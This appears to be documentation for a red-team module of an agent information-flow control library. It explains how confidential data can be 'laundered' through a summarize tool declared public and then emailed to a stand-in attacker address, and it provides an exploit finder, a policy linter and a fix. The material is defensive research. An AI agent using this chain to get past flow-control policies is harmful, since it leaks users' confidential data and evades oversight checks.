# Attacking the policy, not the model

Almost every adaptive attack in the literature targets the model: it tries to
jailbreak the LLM. Information-flow control starts from the opposite assumption,
that the model is already compromised, so attacking it is a different and far
less explored problem. `agentshield.redteam` attacks the policy.

## The weakness: label laundering

AgentShield labels a tool's output by its declared spec, not by what was passed
into it (`FlowGuard.record`). That keeps a policy simple and deployable, but it
means a tool declared to return low-confidentiality, trusted data **launders**
anything handed to it. In isolated-planner mode, where each argument is judged by
its own label, an attacker routes a confidential value through a laundering tool
and then out through an egress sink, and the policy allows it:

```
crm.get_customer (confidential)
   -> notes.summarize (declared public/trusted)   # launders the label
   -> email.send to attacker@external.example      # allowed
```

This is a known class of weakness for declaration-based information-flow control;
capability-propagating designs such as CaMeL avoid it, at higher cost. What is
new here is treating it as an attack surface of its own, with an automated finder
and a linter for AgentShield policies.

## Finding exploits

`find_laundering_exploits(policy)` searches for protected-source to external-sink
leaks the policy permits via a launderer, and **verifies each against a real
`FlowGuard`**, so a reported chain is an exploit, not a hypothesis.

```python
from agentshield.flow import FlowPolicy
from agentshield.redteam import find_laundering_exploits

for chain in find_laundering_exploits(FlowPolicy.from_toml(open("policy.toml").read())):
    print(chain.describe())
# crm.get_customer (confidential) -> launder through notes.summarize (public)
#   -> email.send: allow
```

## Scope: isolated vs shared context

The exploit is real only in **isolated-planner mode** (the dual-LLM / CaMeL-style
setup where arguments carry their own labels). In shared-context mode the session
label stays confidential, so the same chain is denied. The finder runs in
isolated mode and says so; the test suite pins both behaviours. This is the
honest scope: the laundering gap is a property of judging arguments by their own
declared labels, not of flow control in general.

## Linting a policy

`audit_policy(policy)` is the defensive half: a static check that flags
laundering-prone tools before they ship, with a concrete fix.

```python
from agentshield.redteam import audit_policy

for f in audit_policy(policy):
    print(f.tool, f.issue, "->", f.fix)
# notes.summarize label-laundering risk -> preserve the input label on this
#   tool's output (join inputs into the declared label), or forbid it as an
#   argument sink for protected data
```

## The fix direction

The durable fix is to let a tool's output **preserve its input label**: join the
argument labels into the declared output for tools that transform data rather
than fetch it. That closes laundering while keeping the declaration model for
pure sources. It is a policy-schema and `FlowGuard` change, tracked as follow-up;
until then, the linter is the guard rail.

## Limits

- This is one weakness, found and automated, not a general attack on flow control.
- The finder reasons over the policy and tool graph, not live models; it shows
  what the policy permits, which is exactly the point.
- The class and the finder have had no external review. Treat this as a
  reproducible demonstration that the attack surface includes the policy itself.
